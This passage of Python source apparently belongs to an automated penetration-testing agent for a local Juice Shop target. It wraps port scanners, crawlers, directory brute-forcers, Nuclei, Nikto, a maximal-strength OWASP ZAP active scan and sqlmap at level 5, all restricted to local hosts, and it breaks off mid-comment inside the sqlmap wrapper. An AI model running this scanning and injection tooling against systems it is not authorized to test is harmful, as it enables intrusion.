# ------------------------------ Port scan -------------------------------

def run_naabu(hosts: list[str]) -> list[dict[str, Any]]:
    safe_hosts = [ensure_local_host(host) for host in hosts]
    if not safe_hosts:
        return []
    proc = _run(["naabu", "-host", ",".join(safe_hosts), "-silent"], timeout=TIMEOUT_NAABU)
    _check_process("naabu", proc)
    results = []
    for line in proc.stdout.splitlines():
        line = line.strip()
        if line:
            results.append(_record("naabu", kind="observation", name="Open TCP port", severity="Informational", url=None, evidence=line))
    return results


def run_nmap(host: str) -> list[dict[str, Any]]:
    safe_host = ensure_local_host(host)
    proc = _run(["nmap", "-sV", "--reason", safe_host], timeout=TIMEOUT_NMAP)
    _check_process("nmap", proc)
    output = (proc.stdout or "").strip()
    return [_record("nmap", kind="observation", name="Nmap service-detection output", severity="Informational", evidence=output[:12000], raw_output=output)] if output else []


# -------------------------------- Crawl ----------------------------------

def _discovered_url_records(tool: str, output: str, target: str) -> list[dict[str, Any]]:
    """Normalize plain-text or JSONL crawler output into clean same-origin URLs."""
    candidates: list[str] = []
    for line in (output or "").splitlines():
        value = line.strip()
        if not value:
            continue
        try:
            item = json.loads(value)
        except json.JSONDecodeError:
            item = None
        if isinstance(item, dict):
            request = item.get("request") if isinstance(item.get("request"), dict) else {}
            response = item.get("response") if isinstance(item.get("response"), dict) else {}
            endpoint = request.get("endpoint") or request.get("url") or item.get("endpoint")
            if isinstance(endpoint, str):
                candidates.append(endpoint)
            xhr_requests = response.get("xhr_requests") or response.get("xhrRequests") or item.get("xhr_requests") or []
            if isinstance(xhr_requests, list):
                for xhr in xhr_requests:
                    if isinstance(xhr, str):
                        candidates.append(xhr)
                    elif isinstance(xhr, dict):
                        xhr_endpoint = xhr.get("endpoint") or xhr.get("url")
                        if isinstance(xhr_endpoint, str):
                            candidates.append(xhr_endpoint)
            continue
        candidates.append(value)

    records: list[dict[str, Any]] = []
    seen: set[str] = set()
    for candidate in candidates:
        absolute_url = urljoin(target.rstrip("/") + "/", candidate)
        if absolute_url in seen or not is_valid_discovered_url(absolute_url, target):
            continue
        seen.add(absolute_url)
        records.append(_record(tool, kind="observation", name="Discovered URL", url=absolute_url, evidence=absolute_url))
    return records


def run_katana(url: str) -> list[dict[str, Any]]:
    """Run Katana with JavaScript parsing, forms, headless rendering and XHR capture.

    XHR endpoints are emitted inside JSONL response metadata, so JSONL mode is
    mandatory for the headless pass. Older builds fall back to simpler modes.
    """
    safe_url = ensure_local_url(url)
    auth = ["-H", CURRENT_AUTH_HEADER] if CURRENT_AUTH_HEADER else []
    attempts = [
        (
            ["katana", "-u", safe_url, "-silent", "-depth", "3", "-jc", "-aff", "-hl", "-xhr", "-j", *auth],
            TIMEOUT_KATANA,
            "headless JavaScript/XHR crawl",
        ),
        (
            ["katana", "-u", safe_url, "-silent", "-depth", "3", "-jc", "-aff", "-j", *auth],
            TIMEOUT_KATANA,
            "JavaScript/form crawl without headless browser",
        ),
        (
            ["katana", "-u", safe_url, "-silent", "-depth", "3", "-jc", "-j", *auth],
            TIMEOUT_KATANA,
            "JavaScript endpoint parsing",
        ),
    ]
    proc: subprocess.CompletedProcess[str] | None = None
    errors: list[str] = []
    for index, (command, timeout, label) in enumerate(attempts):
        try:
            proc = _run(command, timeout=timeout)
            if proc.returncode != 0:
                diagnostic = (proc.stderr or proc.stdout or f"Katana exited with status {proc.returncode}").strip()
                raise RuntimeError(diagnostic[-1200:])
            break
        except (subprocess.TimeoutExpired, RuntimeError) as exc:
            errors.append(f"{label}: {exc}")
            if index < len(attempts) - 1:
                print(f"  -> Katana {label} unavailable; trying a simpler mode: {exc}", flush=True)
    if proc is None or proc.returncode != 0:
        raise RuntimeError("Katana crawl failed in all supported modes: " + " | ".join(errors))
    return _discovered_url_records("katana", proc.stdout, safe_url)


def run_hakrawler(url: str) -> list[dict[str, Any]]:
    safe_url = ensure_local_url(url)
    cmd = ["hakrawler"]
    if CURRENT_AUTH_HEADER:
        cmd.extend(["-h", CURRENT_AUTH_HEADER])
    proc = _run(cmd, input_data=safe_url + "\n", timeout=TIMEOUT_HAKRAWLER)
    _check_process("hakrawler", proc)
    return _discovered_url_records("hakrawler", proc.stdout, safe_url)


# ------------------------- Parameter discovery --------------------------

def run_arjun(url: str) -> list[dict[str, Any]]:
    """Discover hidden HTTP query parameters on one endpoint using Arjun.

    Each discovered parameter is emitted as a same-origin observation URL carrying
    that single parameter (e.g. ``<endpoint>?id=1``). Those parameterized URLs then
    become valid candidates for the SQLi/XSS/command-injection wrappers, which only
    run against a parameter that is actually present in the URL query string.
    """
    safe_url = ensure_local_url(url)
    import tempfile

    discovered_params: list[str] = []
    with tempfile.NamedTemporaryFile("r", suffix=".json", delete=True) as handle:
        proc = _run(["arjun", "-u", safe_url, "-oJ", handle.name, "-m", "GET"], timeout=TIMEOUT_ARJUN)
        _check_process("arjun", proc)
        try:
            handle.seek(0)
            payload = json.load(handle)
        except (json.JSONDecodeError, ValueError):
            payload = {}
    # Arjun's JSON maps each tested URL to a record that includes a "params" list.
    for record in (payload.values() if isinstance(payload, dict) else []):
        if not isinstance(record, dict):
            continue
        params = record.get("params")
        if isinstance(params, list):
            discovered_params.extend(str(param) for param in params if isinstance(param, str) and param.strip())

    records: list[dict[str, Any]] = []
    seen: set[str] = set()
    base = safe_url.split("?", 1)[0].split("#", 1)[0]
    for param in dict.fromkeys(discovered_params):
        separator = "&" if "?" in base else "?"
        param_url = f"{base}{separator}{param}=1"
        if param_url in seen or not is_valid_discovered_url(param_url, safe_url):
            continue
        seen.add(param_url)
        records.append(_record(
            "arjun",
            kind="observation",
            name="Discovered HTTP parameter",
            url=param_url,
            parameter=param,
            evidence=f"Arjun identified query parameter '{param}' on {base}",
        ))
    return records


# ------------------------- Directory discovery --------------------------

def _probe_wildcard_response(base_url: str) -> dict[str, Any]:
    """Probe two random paths to identify SPA/custom wildcard responses.

    A matching status and body fingerprint on independent random paths means
    directory enumeration would report the fallback page as every path.
    """
    signatures: list[dict[str, Any]] = []
    for _ in range(2):
        # Use a plain alphanumeric segment (no leading dot). A dot-prefixed path
        # is treated as a dotfile by many static handlers (Juice Shop included)
        # and 404s, which would hide the SPA catch-all that returns 200 + index
        # for ordinary wordlist words and cause the whole wordlist to "match".
        probe_url = f"{base_url}/pentestagent{uuid.uuid4().hex}nonexistent"
        response = requests.get(
            probe_url,
            timeout=REQUEST_TIMEOUT,
            allow_redirects=False,
            headers={"Cache-Control": "no-cache, no-store", "Pragma": "no-cache", **_auth_header_dict()},
        )
        body = response.content or b""
        signatures.append({
            "status": int(response.status_code),
            "length": len(body),
            "sha256": hashlib.sha256(body).hexdigest(),
            "content_type": response.headers.get("Content-Type", "").split(";", 1)[0].lower(),
            "location": response.headers.get("Location", ""),
        })
    first, second = signatures
    same_fallback = (
        first["status"] == second["status"]
        and first["status"] in WILDCARD_MATCH_STATUSES
        and first["length"] == second["length"]
        and first["content_type"] == second["content_type"]
        and first["location"] == second["location"]
    )
    return {"is_wildcard": same_fallback, "probes": signatures}


def _wildcard_skip_record(tool: str, baseline: dict[str, Any]) -> dict[str, Any]:
    first = baseline["probes"][0]
    second = baseline["probes"][1]
    return _record(
        tool,
        kind="tool_output",
        name=f"{tool} skipped: wildcard response detected",
        severity="Informational",
        confidence="Two independent random paths returned the same fallback fingerprint",
        evidence=(
            f"Directory brute-forcing was skipped to prevent SPA/custom-404 false positives. "
            f"Baseline status={first['status']}; body length={first['length']}; "
            f"SHA-256={first['sha256']}; content-type={first['content_type']}."
        ),
    )


def run_ffuf(url: str, wordlist: str | None = None) -> list[dict[str, Any]]:
    safe_url = ensure_local_url(url).rstrip("/")
    selected_wordlist = str(Path(wordlist).expanduser().resolve()) if wordlist else resolve_wordlist()
    if not Path(selected_wordlist).is_file():
        raise FileNotFoundError(f"FFUF wordlist does not exist: {selected_wordlist}")
    baseline = _probe_wildcard_response(safe_url)
    if baseline["is_wildcard"]:
        print("  -> FFUF skipped: random nonexistent paths return the same wildcard page.", flush=True)
        return [_wildcard_skip_record("ffuf", baseline)]
    cmd = ["ffuf", "-u", f"{safe_url}/FUZZ", "-w", selected_wordlist, "-mc", "200,204,301,302,307,401,403", "-s"]
    if CURRENT_AUTH_HEADER:
        cmd.extend(["-H", CURRENT_AUTH_HEADER])
    proc = _run(cmd, timeout=TIMEOUT_FFUF)
    _check_process("ffuf", proc)
    results = []
    for line in proc.stdout.splitlines():
        value = line.strip()
        if value:
            found_url = value if value.startswith(("http://", "https://")) else f"{safe_url}/{value.lstrip('/')}"
            if is_valid_discovered_url(found_url, safe_url):
                results.append(_record("ffuf", kind="observation", name="Discovered web path", url=found_url, evidence=value))
    return results


def run_gobuster(url: str, wordlist: str | None = None) -> list[dict[str, Any]]:
    safe_url = ensure_local_url(url).rstrip("/")
    selected_wordlist = str(Path(wordlist).expanduser().resolve()) if wordlist else resolve_wordlist()
    if not Path(selected_wordlist).is_file():
        raise FileNotFoundError(f"Gobuster wordlist does not exist: {selected_wordlist}")
    baseline = _probe_wildcard_response(safe_url)
    if baseline["is_wildcard"]:
        print("  -> Gobuster skipped: random nonexistent paths return the same wildcard page.", flush=True)
        return [_wildcard_skip_record("gobuster", baseline)]
    cmd = ["gobuster", "dir", "-u", safe_url, "-w", selected_wordlist, "-q", "--no-color"]
    if CURRENT_AUTH_HEADER:
        cmd.extend(["-H", CURRENT_AUTH_HEADER])
    proc = _run(cmd, timeout=TIMEOUT_GOBUSTER)
    # Gobuster has its own server-side wildcard detector. If our probe did not
    # catch the fallback page but gobuster does, treat it as a clean skip rather
    # than a hard error, mirroring the ffuf behaviour above.
    combined = (proc.stdout or "") + (proc.stderr or "")
    if proc.returncode != 0 and "wildcard" in combined.lower():
        print("  -> Gobuster skipped: server returns a wildcard response for nonexistent paths.", flush=True)
        return [_wildcard_skip_record("gobuster", baseline)]
    _check_process("gobuster", proc)
    results = []
    for line in proc.stdout.splitlines():
        value = line.strip()
        if not value:
            continue
        path_match = re.match(r"^(?P<path>/[^\s]+)", value)
        found_url = f"{safe_url}{path_match.group('path')}" if path_match else None
        if found_url and not is_valid_discovered_url(found_url, safe_url):
            found_url = None
        results.append(_record(
            "gobuster", kind="observation", name="Discovered web path",
            url=found_url, evidence=value,
        ))
    return results


# ------------------------- Vulnerability scanning -----------------------

def run_nuclei(url: str) -> list[dict[str, Any]]:
    safe_url = ensure_local_url(url)
    cmd = ["nuclei", "-u", safe_url, "-jsonl", "-silent", "-no-color"]
    if CURRENT_AUTH_HEADER:
        cmd.extend(["-H", CURRENT_AUTH_HEADER])
    proc = _run(cmd, timeout=TIMEOUT_NUCLEI)
    _check_process("nuclei", proc)
    findings = []
    for line in proc.stdout.splitlines():
        try:
            item = json.loads(line)
        except (json.JSONDecodeError, TypeError):
            continue
        info = item.get("info") if isinstance(item.get("info"), dict) else {}
        classification = info.get("classification") if isinstance(info.get("classification"), dict) else {}
        references = info.get("reference")
        findings.append(_record(
            "nuclei",
            kind="finding",
            name=info.get("name") or item.get("template-id") or "Nuclei finding",
            severity=info.get("severity") or item.get("severity"),
            confidence=item.get("matcher-name") or "Not supplied",
            url=item.get("matched-at") or item.get("host") or safe_url,
            method=item.get("type"),
            parameter=None,
            evidence="; ".join(map(str, item.get("extracted-results") or [])) or item.get("matcher-name") or line,
            root_cause=info.get("description"),
            remediation=info.get("remediation"),
            reference=references,
            cvss_vector=classification.get("cvss-metrics"),
            cvss_score=classification.get("cvss-score"),
            raw_output=line,
        ))
    return findings


def run_nikto(url: str) -> list[dict[str, Any]]:
    safe_url = ensure_local_url(url)
    proc = _run(["nikto", "-h", safe_url, "-nointeractive"], timeout=TIMEOUT_NIKTO)
    _check_process("nikto", proc)
    output = (proc.stdout or "").strip()
    # Nikto's text output is retained as a scanner observation; severity is not
    # invented when the output does not expose a consistent machine-readable field.
    return [_record("nikto", kind="tool_output", name="Nikto scan output", severity="Unclassified", evidence=output[:12000], raw_output=output)] if output else []


# ---------------------------- OWASP ZAP API -----------------------------
def zap_health_check() -> str:
    try:
        response = requests.get(f"{ZAP_API}/JSON/core/view/version/", timeout=REQUEST_TIMEOUT)
        response.raise_for_status()
        return str(response.json().get("version", "unknown"))
    except requests.RequestException as exc:
        raise RuntimeError(f"ZAP API is not reachable at {ZAP_API}: {exc}") from exc


def _zap_poll_status(endpoint: str, scan_id: str, timeout_seconds: int, label: str) -> bool:
    """Poll a ZAP spider/active-scan until it reaches 100% or the budget runs out.

    Returns True if it finished, False if it timed out. It deliberately does NOT
    raise on timeout: ZAP accumulates spider URLs and alerts AS IT RUNS, so a scan
    that is only partway done has still produced real results. The old behaviour
    raised, which threw away every alert ZAP had already found when a big target
    ran past the time budget. The caller now harvests whatever exists either way.
    """
    deadline = time.monotonic() + timeout_seconds
    while time.monotonic() < deadline:
        response = requests.get(
            f"{ZAP_API}{endpoint}",
            params={"scanId": scan_id},
            timeout=REQUEST_TIMEOUT,
        )
        response.raise_for_status()
        status = str(response.json().get("status", "0"))
        print(f"  -> ZAP {label} progress: {status}%", flush=True)
        if status == "100":
            return True
        time.sleep(5)
    print(f"  -> ZAP {label} hit its {timeout_seconds}s budget; keeping the partial results found so far.", flush=True)
    return False


# ZAP 2.17.0's AJAX Spider results endpoint returns raw HTTP message records
# (requestHeader/responseHeader/body), not a plain URL list or a {"url": ...}
# dict as older ZAP versions/examples suggest. Confirmed live: without this
# parser every single result was silently discarded (0 URLs reported even when
# the spider genuinely visited and recorded pages), because `result.get("url")`
# never existed on this payload shape.
_HTTP_REQUEST_LINE_RE = re.compile(r"^[A-Z]+\s+(\S+)\s+HTTP/")


def _extract_ajax_spider_url(result: Any) -> str | None:
    if isinstance(result, str):
        return result
    if not isinstance(result, dict):
        return None
    direct = result.get("url")
    if isinstance(direct, str) and direct:
        return direct
    request_header = result.get("requestHeader")
    if isinstance(request_header, str) and request_header:
        first_line = request_header.split("\r\n", 1)[0].split("\n", 1)[0]
        match = _HTTP_REQUEST_LINE_RE.match(first_line)
        if match:
            return match.group(1)
    return None


def _zap_ajax_spider_browser_id() -> str | None:
    try:
        response = requests.get(f"{ZAP_API}/JSON/ajaxSpider/view/optionBrowserId/", timeout=REQUEST_TIMEOUT)
        response.raise_for_status()
        return response.json().get("BrowserId")
    except Exception:
        return None


def _zap_set_ajax_spider_browser_id(browser_id: str) -> None:
    requests.get(
        f"{ZAP_API}/JSON/ajaxSpider/action/setOptionBrowserId/",
        params={"String": browser_id},
        timeout=REQUEST_TIMEOUT,
    ).raise_for_status()


def _zap_run_ajax_spider(url: str, context_name: str) -> list[str]:
    """Run ZAP's browser-based AJAX Spider and return its discovered URLs.

    If the currently configured browser (often "firefox-headless") finds zero
    URLs, this falls back to "htmlunit" and retries once. Confirmed on this
    project's Mac: firefox-headless fails to launch at all because macOS blocks
    Java from reading ~/Library/Application Support/Firefox/profiles.ini (a TCC
    privacy restriction, not something this code can grant); htmlunit is a
    pure-Java headless browser bundled with ZAP's Selenium add-on, so it needs
    no OS browser process and is unaffected by that restriction.
    """
    discovered = _zap_run_ajax_spider_once(url, context_name)
    if discovered:
        return discovered
    current_browser = _zap_ajax_spider_browser_id()
    if current_browser and current_browser != "htmlunit":
        print(
            f"  -> ZAP AJAX Spider found 0 URLs with browser '{current_browser}'; "
            "retrying once with 'htmlunit' (pure-Java, no OS browser required).",
            flush=True,
        )
        try:
            _zap_set_ajax_spider_browser_id("htmlunit")
            discovered = _zap_run_ajax_spider_once(url, context_name)
        except Exception as exc:
            print(f"  -> htmlunit retry failed: {exc}", flush=True)
        finally:
            # Restore the original setting so this call has no lasting side effect.
            try:
                _zap_set_ajax_spider_browser_id(current_browser)
            except Exception:
                pass
    return discovered


def _zap_run_ajax_spider_once(url: str, context_name: str) -> list[str]:
    """Run exactly one AJAX Spider pass with ZAP's currently configured browser."""
    status_response = requests.get(
        f"{ZAP_API}/JSON/ajaxSpider/view/status/", timeout=REQUEST_TIMEOUT
    )
    status_response.raise_for_status()
    current_status = str(status_response.json().get("status", "")).lower()
    if current_status == "running":
        raise RuntimeError("ZAP AJAX Spider is already running; refusing to start a concurrent crawl.")

    start_response = requests.get(
        f"{ZAP_API}/JSON/ajaxSpider/action/scan/",
        params={"url": url, "contextName": context_name, "subtreeOnly": "true"},
        timeout=REQUEST_TIMEOUT,
    )
    start_response.raise_for_status()
    start_payload = start_response.json()
    if "code" in start_payload and "message" in start_payload:
        raise RuntimeError(f"ZAP AJAX Spider could not start: {start_payload}")

    deadline = time.monotonic() + ZAP_AJAX_SPIDER_TIMEOUT
    time.sleep(1)
    while time.monotonic() < deadline:
        poll_response = requests.get(
            f"{ZAP_API}/JSON/ajaxSpider/view/status/", timeout=REQUEST_TIMEOUT
        )
        poll_response.raise_for_status()
        status = str(poll_response.json().get("status", "")).strip().lower()
        if status == "stopped":
            break
        if status != "running":
            raise RuntimeError(f"Unexpected ZAP AJAX Spider status: {status!r}")
        print("  -> ZAP AJAX Spider is running...", flush=True)
        time.sleep(3)
    else:
        try:
            requests.get(f"{ZAP_API}/JSON/ajaxSpider/action/stop/", timeout=REQUEST_TIMEOUT).raise_for_status()
        finally:
            raise TimeoutError(f"ZAP AJAX Spider did not stop within {ZAP_AJAX_SPIDER_TIMEOUT} seconds.")

    discovered: list[str] = []
    offset = 0
    page_size = 500
    while True:
        results_response = requests.get(
            f"{ZAP_API}/JSON/ajaxSpider/view/results/",
            params={"start": offset, "count": page_size},
            timeout=REQUEST_TIMEOUT,
        )
        results_response.raise_for_status()
        result_payload = results_response.json()
        raw_results = result_payload.get("results", [])
        if not isinstance(raw_results, list):
            raise RuntimeError(f"Unexpected ZAP AJAX Spider results payload: {result_payload}")
        for result in raw_results:
            candidate = _extract_ajax_spider_url(result)
            if is_valid_discovered_url(candidate, url):
                discovered.append(candidate)
        if len(raw_results) < page_size:
            break
        offset += page_size
    return list(dict.fromkeys(discovered))


ZAP_MAX_SCAN_POLICY = "Pentest Agent Max"
# Every active-scan rule category, explicitly set to HIGH attack strength and
# LOW alert threshold (reports even lower-confidence findings — "don't skip
# minor things" means the active scanner's own sensitivity too, not just which
# tools get run). Confirmed live: a category's own "DEFAULT" strength field
# does not reliably reflect a policy-wide default passed at creation time, so
# each category is set explicitly rather than trusted to inherit anything.
_ZAP_SCAN_CATEGORY_IDS = ("0", "1", "2", "3", "4")


def _ensure_zap_max_scan_policy() -> str:
    """Create (idempotently) a dedicated maximal-thoroughness scan policy.

    Deliberately a separate named policy, not a mutation of ZAP's own "Default
    Policy" or any other pre-existing policy — this never silently changes
    settings the operator may have configured for other work in the same ZAP
    instance.
    """
    requests.get(
        f"{ZAP_API}/JSON/ascan/action/addScanPolicy/",
        params={"scanPolicyName": ZAP_MAX_SCAN_POLICY, "alertThreshold": "LOW", "attackStrength": "HIGH"},
        timeout=REQUEST_TIMEOUT,
    )  # no raise_for_status: "already exists" is an expected, harmless outcome
    for category_id in _ZAP_SCAN_CATEGORY_IDS:
        requests.get(
            f"{ZAP_API}/JSON/ascan/action/setPolicyAttackStrength/",
            params={"id": category_id, "attackStrength": "HIGH", "scanPolicyName": ZAP_MAX_SCAN_POLICY},
            timeout=REQUEST_TIMEOUT,
        ).raise_for_status()
        requests.get(
            f"{ZAP_API}/JSON/ascan/action/setPolicyAlertThreshold/",
            params={"id": category_id, "alertThreshold": "LOW", "scanPolicyName": ZAP_MAX_SCAN_POLICY},
            timeout=REQUEST_TIMEOUT,
        ).raise_for_status()
    return ZAP_MAX_SCAN_POLICY


def _ensure_zap_context(url: str) -> tuple[str, str]:
    """Create/reuse a ZAP context containing only the exact local target origin."""
    parts = urlsplit(url)
    host = parts.hostname or "127.0.0.1"
    if ":" in host and not host.startswith("["):
        host = f"[{host}]"
    port = f":{parts.port}" if parts.port else ""
    origin = f"{parts.scheme}://{host}{port}"
    # Escape regex metacharacters so the include rule matches one exact origin.
    scope_regex = rf"^{re.escape(origin)}(?:/.*)?$"
    context_name = "Local Juice Shop Agent"

    context_list_response = requests.get(
        f"{ZAP_API}/JSON/context/view/contextList/", timeout=REQUEST_TIMEOUT
    )
    context_list_response.raise_for_status()
    context_names = context_list_response.json().get("contextList", [])
    if context_name not in context_names:
        create_response = requests.get(
            f"{ZAP_API}/JSON/context/action/newContext/",
            params={"contextName": context_name}, timeout=REQUEST_TIMEOUT,
        )
        create_response.raise_for_status()

    # Replace the context's include/exclude regex lists instead of merely adding
    # a rule. This prevents stale rules from a previous session broadening scope.
    regex_response = requests.get(
        f"{ZAP_API}/JSON/context/action/setContextRegexs/",
        params={
            "contextName": context_name,
            "incRegexs": json.dumps([scope_regex]),
            "excRegexs": json.dumps([]),
        },
        timeout=REQUEST_TIMEOUT,
    )
    regex_response.raise_for_status()

    scope_response = requests.get(
        f"{ZAP_API}/JSON/context/action/setContextInScope/",
        params={"contextName": context_name, "booleanInScope": "true"},
        timeout=REQUEST_TIMEOUT,
    )
    scope_response.raise_for_status()

    details_response = requests.get(
        f"{ZAP_API}/JSON/context/view/context/",
        params={"contextName": context_name}, timeout=REQUEST_TIMEOUT,
    )
    details_response.raise_for_status()
    details_payload = details_response.json()
    context_info = details_payload.get("context", details_payload)
    context_id = str(context_info.get("id", ""))
    if not context_id:
        raise RuntimeError("ZAP context exists but its ID could not be read; refusing an unscoped active scan.")
    return context_name, context_id


_ZAP_AUTH_REPLACER_DESC = "pentest-agent-auth-header"


def _zap_set_auth_replacer(url: str) -> None:
    """Make ZAP inject CURRENT_AUTH_HEADER into every request to this origin.

    Scoped to the exact target origin (same regex approach as the ZAP context)
    so the header is never sent to any other host. Without this, ZAP's spider
    and active scan run completely unauthenticated — confirmed live: an
    authenticated endpoint returns 401 with no header, 200 with real data with
    one — so an entire class of findings is invisible to ZAP otherwise.
    """
    if not CURRENT_AUTH_HEADER or ":" not in CURRENT_AUTH_HEADER:
        return
    key, _, value = CURRENT_AUTH_HEADER.partition(":")
    parts = urlsplit(url)
    host = parts.hostname or ""
    if ":" in host and not host.startswith("["):
        host = f"[{host}]"
    port = f":{parts.port}" if parts.port else ""
    origin_regex = rf"^{re.escape(f'{parts.scheme}://{host}{port}')}(?:/.*)?$"
    response = requests.get(
        f"{ZAP_API}/JSON/replacer/action/addRule/",
        params={
            "description": _ZAP_AUTH_REPLACER_DESC,
            "enabled": "true",
            "matchType": "REQ_HEADER",
            "matchRegex": "false",
            "matchString": key.strip(),
            "replacement": value.strip(),
            "initiators": "",
            "url": origin_regex,
        },
        timeout=REQUEST_TIMEOUT,
    )
    response.raise_for_status()


def _zap_clear_auth_replacer() -> None:
    try:
        requests.get(
            f"{ZAP_API}/JSON/replacer/action/removeRule/",
            params={"description": _ZAP_AUTH_REPLACER_DESC},
            timeout=REQUEST_TIMEOUT,
        ).raise_for_status()
    except Exception:
        pass


def run_zap(url: str) -> list[dict[str, Any]]:
    safe_url = ensure_local_url(url)
    version = zap_health_check()
    print(f"  -> Connected to ZAP {version} at {ZAP_API}", flush=True)
    context_name, context_id = _ensure_zap_context(safe_url)
    if CURRENT_AUTH_HEADER:
        _zap_set_auth_replacer(safe_url)
        print("  -> ZAP will send the configured Authorization header to the target.", flush=True)

    try:
        return _run_zap_scan(safe_url, context_name, context_id)
    finally:
        if CURRENT_AUTH_HEADER:
            _zap_clear_auth_replacer()


def _run_zap_scan(safe_url: str, context_name: str, context_id: str) -> list[dict[str, Any]]:
    ajax_urls: list[str] = []
    try:
        ajax_urls = _zap_run_ajax_spider(safe_url, context_name)
        print(f"  -> ZAP AJAX Spider discovered {len(ajax_urls)} same-origin URL(s).", flush=True)
    except Exception as exc:
        # The standalone Katana crawler also performs JS parsing and headless
        # XHR extraction, so an unavailable ZAP AJAX Spider must not abort ZAP.
        print(f"  -> ZAP AJAX Spider unavailable or incomplete; continuing with traditional spider: {exc}", flush=True)

    spider_response = requests.get(
        f"{ZAP_API}/JSON/spider/action/scan/",
        params={"url": safe_url, "maxChildren": "0", "recurse": "true", "contextName": context_name},
        timeout=REQUEST_TIMEOUT,
    )
    spider_response.raise_for_status()
    spider_id = str(spider_response.json().get("scan", ""))
    if not spider_id:
        raise RuntimeError(f"ZAP did not return a spider scan ID: {spider_response.text[:500]}")
    _zap_poll_status("/JSON/spider/view/status/", spider_id, ZAP_SPIDER_TIMEOUT, "spider")

    # Add the URLs discovered by ZAP's spider to the result stream so the agent
    # can use same-origin parameterized routes in later tool decisions.
    spider_results_response = requests.get(
        f"{ZAP_API}/JSON/spider/view/results/",
        params={"scanId": spider_id},
        timeout=REQUEST_TIMEOUT,
    )
    spider_results_response.raise_for_status()
    spider_urls = spider_results_response.json().get("results", [])
    if not isinstance(spider_urls, list):
        spider_urls = []
    all_spider_urls = list(dict.fromkeys([*ajax_urls, *spider_urls]))

    scan_policy_name = _ensure_zap_max_scan_policy()
    scan_response = requests.get(
        f"{ZAP_API}/JSON/ascan/action/scan/",
        params={
            "url": safe_url, "recurse": "true", "inScopeOnly": "true",
            "contextId": context_id, "scanPolicyName": scan_policy_name,
        },
        timeout=REQUEST_TIMEOUT,
    )
    scan_response.raise_for_status()
    scan_id = str(scan_response.json().get("scan", ""))
    if not scan_id:
        raise RuntimeError(f"ZAP did not return an active scan ID: {scan_response.text[:500]}")
    finished = _zap_poll_status("/JSON/ascan/view/status/", scan_id, ZAP_ACTIVE_SCAN_TIMEOUT, "active scan")
    active_scan_progress = 100
    if not finished:
        # Capture how far it got (for the report status line) before stopping it.
        try:
            _s = requests.get(f"{ZAP_API}/JSON/ascan/view/status/", params={"scanId": scan_id}, timeout=REQUEST_TIMEOUT)
            active_scan_progress = int(str(_s.json().get("status", "0")) or "0")
        except (requests.RequestException, ValueError):
            active_scan_progress = -1
        # Tell ZAP to stop the overrunning scan so it does not keep consuming the
        # daemon and block the next run; the alerts it already raised are kept.
        try:
            requests.get(f"{ZAP_API}/JSON/ascan/action/stop/", params={"scanId": scan_id}, timeout=REQUEST_TIMEOUT)
        except requests.RequestException:
            pass

    findings: list[dict[str, Any]] = []
    for found_url in all_spider_urls:
        if not is_valid_discovered_url(found_url, safe_url):
            continue
        findings.append(_record("zap", kind="observation", name="ZAP spider discovered URL", url=found_url, evidence=found_url))
    # Harvest the alerts ZAP accumulated. This was the last silent "lose
    # everything" path: it used the 15s REQUEST_TIMEOUT and was unwrapped, so a
    # slow/large fetch threw and discarded every ZAP finding. It now gets its own
    # longer budget (ZAP_RESULT_TIMEOUT) and any error ends pagination with the
    # alerts collected so far, rather than aborting the whole ZAP step.
    offset = 0
    page_size = 500
    alert_fetch_ok = True
    while True:
        try:
            response = requests.get(
                f"{ZAP_API}/JSON/core/view/alerts/",
                params={"baseurl": safe_url, "start": offset, "count": page_size},
                timeout=ZAP_RESULT_TIMEOUT,
            )
            response.raise_for_status()
            alerts = response.json().get("alerts", [])
        except (requests.RequestException, ValueError) as exc:
            print(f"  -> ZAP alert fetch stopped early ({type(exc).__name__}); keeping {len(findings)} record(s) collected so far.", flush=True)
            alert_fetch_ok = False
            break
        for alert in alerts:
            findings.append(_record(
                "zap",
                kind="finding",
                name=alert.get("alert") or "ZAP alert",
                severity=alert.get("risk") or "Unclassified",
                confidence=alert.get("confidence"),
                url=alert.get("url") if is_valid_discovered_url(alert.get("url"), safe_url) else None,
                method=alert.get("method"),
                parameter=alert.get("param"),
                evidence=alert.get("evidence"),
                root_cause=alert.get("description"),
                remediation=alert.get("solution"),
                reference=alert.get("reference"),
                verified=False,
                raw_output=json.dumps(alert, ensure_ascii=False),
            ))
        if len(alerts) < page_size:
            break
        offset += page_size

    # A single, explicit status record (not a finding) so the operator can always
    # tell a complete ZAP scan from a partial one — the count no longer looks
    # random. reporting.py surfaces this as a one-line note in the reports.
    if finished:
        status_note = "ZAP active scan completed in full."
    elif active_scan_progress >= 0:
        status_note = (f"ZAP active scan stopped at {active_scan_progress}% (time budget reached); "
                       "ZAP findings are partial — raise PENTEST_ZAP_ACTIVE_SCAN_TIMEOUT for a full scan.")
    else:
        status_note = ("ZAP active scan did not complete (time budget reached); ZAP findings are partial — "
                       "raise PENTEST_ZAP_ACTIVE_SCAN_TIMEOUT for a full scan.")
    if not alert_fetch_ok:
        status_note += " Alert download was cut short, so some alerts may be missing."
    findings.insert(0, _record(
        "zap", kind="tool_output", name="ZAP scan status",
        severity="Unclassified", evidence=status_note, raw_output=status_note,
    ))
    return findings


# ----------------------- Exploit-confirmation tools ---------------------
def run_sqlmap(url: str, param: str | None = None, data: str | None = None) -> list[dict[str, Any]]:
    safe_url = ensure_local_url(url)
    # --level=5 is sqlmap's MAXIMUM detection level (1-5): on top of the default
    # GET/POST points it also tests the Cookie header, the User-Agent/Referer, the
    # Host header, and every other HTTP header, and widens the payload boundaries
    # tried per point. This surfaces more genuinely-injectable vectors (the goal:
    # more real High/Critical confirmations), and sqlmap's own CRITICAL message at
    # lower levels explicitly tells you to raise it when nothing is found.
    # --risk stays at the default 1 on purpose: --level controls WHERE sqlmap
    # looks (safe to maximise), while --risk controls HOW destructive the payloads
    # are (heavier OR-based tests that can alter data) and must stay conservative
    # on any target, including a real authorized one. So this raises thoroughness
    # without raising danger. Trade-off: level 5 tests far more per parameter, so
    # a single probe can take noticeably longer (and may hit the timeout below);
    # dial back to 4 if full scans get too slow.
    cmd = ["sqlmap", "-u", safe_url, "--batch", "--risk=1", "--level=5"]
    if param:
        cmd.extend(["-p", param])
    if data:
        # sqlmap auto-detects a JSON body from --data's own content (confirmed
        # in its source: JSON_LIKE_RECOGNITION_REGEX), so no extra flag needed
        # for a POST-body test to inject into the named field above.
        cmd.extend(["--data", data])
        # Confirmed live: a login/register endpoint legitimately returns 401/403
        # for the placeholder credentials in the probe body, and sqlmap's own
        # baseline check otherwise treats that as fatal ("not authorized...") and
        # refuses to test at all — exactly the response its own CRITICAL message
